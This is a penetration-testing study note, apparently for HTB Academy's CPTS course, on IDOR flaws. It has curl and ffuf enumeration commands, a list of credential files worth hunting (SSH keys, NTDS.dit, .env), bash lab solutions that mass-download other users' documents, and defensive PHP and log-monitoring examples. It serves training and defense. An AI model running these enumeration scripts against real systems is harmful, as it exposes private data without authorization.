```markdown
---
tags:
  - cpts
  - penetration-testing
  - idor
date: "2023-10-18"
status: complete
difficulty: intermediate
---

# Insecure Direct Object References (IDOR)

> **🎯 Objective:** Accessing data that should not be accessible by manipulating object references

---

## 📋 Overview

Insecure Direct Object References (IDOR) is a common web vulnerability where applications use sequential numbers or user IDs to identify items without proper authorization checks. This can lead to unauthorized access and data breaches.

**Key Concepts:**
- **Static File IDOR:** Direct file access with predictable names
- **Parameter-based IDOR:** URL parameters with object references  
- **Encoded/Hashed IDOR:** Obfuscated but reversible references
- **Function-based IDOR:** AJAX calls and API endpoints

---

## 🔍 Phase 1: Discovery & Enumeration

### Initial Reconnaissance
```bash
# Look for sequential numbers or identifiers
http://target.com/profile.php?uid=1
http://target.com/documents.php?file_id=123
http://target.com/api/users/456
```

### Service-Specific Enumeration
```bash
# Test incremental values
curl http://target.com/profile.php?uid=2
curl http://target.com/profile.php?uid=0

# Automated fuzzing
ffuf -u "http://target.com/profile.php?uid=FUZZ" -w <(seq 1 1000)
```

### High-Value Targets to Search For

| File/Artifact | Why It Matters |
|---|---|
| `creds.txt` / `credentials.xml` | Plaintext credentials |
| `backup.zip` / `*.bak` / `*.old` | Forgotten sensitive data |
| `KeePass (*.kdbx)` | Password database |
| `web.config` / `config.php` | DB connection strings |
| `groups.xml` / `services.xml` | GPP Password (cpassword) |
| `id_rsa` / `id_ed25519` | SSH private keys |
| `database.yml` / `.env` | Framework DB configs |
| `*.vpn` / `*.ovpn` | VPN profiles |
| `unattend.xml` / `sysprep.inf` | Windows unattend creds |
| `NTDS.dit` / `SAM` / `SYSTEM` | Domain hash extraction |

> [!TIP] Keyword Search Strategy
> Always grep for these keywords in downloaded files:
> ```text
> password | passwd | pwd | secret | token | key | credential
> conn | connect | auth | login | admin | root | backup
> ```

---

## 💥 Phase 2: Vulnerability Identification

### Common Findings Matrix

| Finding | Impact | Severity |
|---|---|---|
| Static File IDOR | Unauthorized access to sensitive files | High |
| Parameter-based IDOR | Access control bypass via URL parameters | Medium |
| Encoded/Hashed IDOR | Reversibility of encoded references | Low-Medium |
| Function-based IDOR | AJAX calls and API endpoints without proper authorization checks | Medium |

### Security Testing Checklist
- [ ] Test all URL parameters with different values
- [ ] Analyze JavaScript code for hidden API calls  
- [ ] Check file naming patterns for predictability
- [ ] Test encoded/hashed parameters for reversibility
- [ ] Verify authorization on all data access points
- [ ] Monitor for mass enumeration attempts

---

## 🔍 Phase 1: Discovery & Enumeration (Continued)

### Advanced IDOR Techniques

#### API Parameter Discovery
```bash
# Test common parameter names
curl "http://target.com/api/user?id=1"
curl "http://target.com/api/user?user_id=1"  
curl "http://target.com/api/user?uid=1"
curl "http://target.com/api/user?userid=1"
```

#### UUID and GUID Bypass
```bash
# Predictable UUID patterns
user1: 00000000-0000-0000-0000-000000000001
user2: 00000000-0000-0000-0000-000000000002

# Time-based UUIDs (can be calculated)
user_created_at_time_X: uuid_for_time_X
```

#### Session-Based IDOR
```http
GET /profile HTTP/1.1
Host: target.com
Cookie: user_id=1; session=abc123

# Try different user_id values
Cookie: user_id=2; session=abc123
```

---

## 🛡️ Phase 3: Prevention & Hardening

### Access Control Implementation
```php
function can_access_user_data($current_user_id, $target_user_id) {
    // Users can only access their own data
    if ($current_user_id == $target_user_id) return true;
    
    // Admins can access all data
    if (is_admin($current_user_id)) return true;
    
    // Managers can access their team data
    if (is_manager($current_user_id) && 
        is_team_member($target_user_id, $current_user_id)) {
        return true;
    }
    
    return false;
}
```

### Indirect Object References
```php
// Instead of direct user IDs
// OLD: /profile.php?uid=123

// Use session-based access
// NEW: /profile.php (get uid from session)

// Or use mapping tables
$mapping = [
    'abc123' => 1,  // Random token maps to user ID
    'def456' => 2,
];
$uid = $mapping[$_GET['token']];
```

---

## 📊 Phase 4: Detection & Monitoring

### Log Analysis
```bash
# Monitor for IDOR attempts
grep -E "uid=|user_id=|id=" /var/log/apache2/access.log | \
grep -E "[?&](uid|user_id|id)=[0-9]+" | \
sort | uniq -c | sort -nr

# Look for rapid sequential requests
awk '{print $1, $7}' /var/log/apache2/access.log | \
grep -E "uid=[0-9]+" | sort | uniq -c | sort -nr
```

---

## HTB Academy Lab Solutions

### Lab 1: Mass Document Enumeration
**Target:** `http://94.237.60.55:37765`
```bash
#!/bin/bash
url="http://94.237.60.55:37765"

for i in {1..20}; do
    # Get document links for each user
    for link in $(curl -s "$url/documents.php?uid=$i" | grep -oP "\/documents.*?\.(pdf|txt)"); do
        wget -q $url/$link
    done
done

# Find the .txt file with flag
ls -la *.txt
cat *.txt
```

### Lab 2: Encoded Contract Bypass
**Target:** `http://94.237.54.192:58374`
```bash
#!/bin/bash
url="http://94.237.54.192:58374"

for i in {1..20}; do
    # Calculate: base64(uid) -> md5  
    hash=$(echo -n $i | base64 -w 0 | md5sum | tr -d ' -')
    curl -sOJ -X POST -d "contract=$hash" "$url/download.php"
done

# Find non-empty file with flag
ls -lAS contract_*
cat contract_*.pdf | grep HTB
```

### Lab 3: API Information Disclosure
**Target:** `http://94.237.54.192:58374`
```bash
# Test API information disclosure
curl -H "Cookie: role=employee" \
     "http://94.237.54.192:58374/profile/api.php/profile/5"

# Extract just the UUID value
curl -s -H "Cookie: role=employee" \
     "http://94.237.54.192:58374/profile/api.php/profile/5" | \
     jq -r '.uuid'
```

---

*IDOR vulnerabilities highlight the critical importance of proper authorization checks and secure access control design in web applications.*
```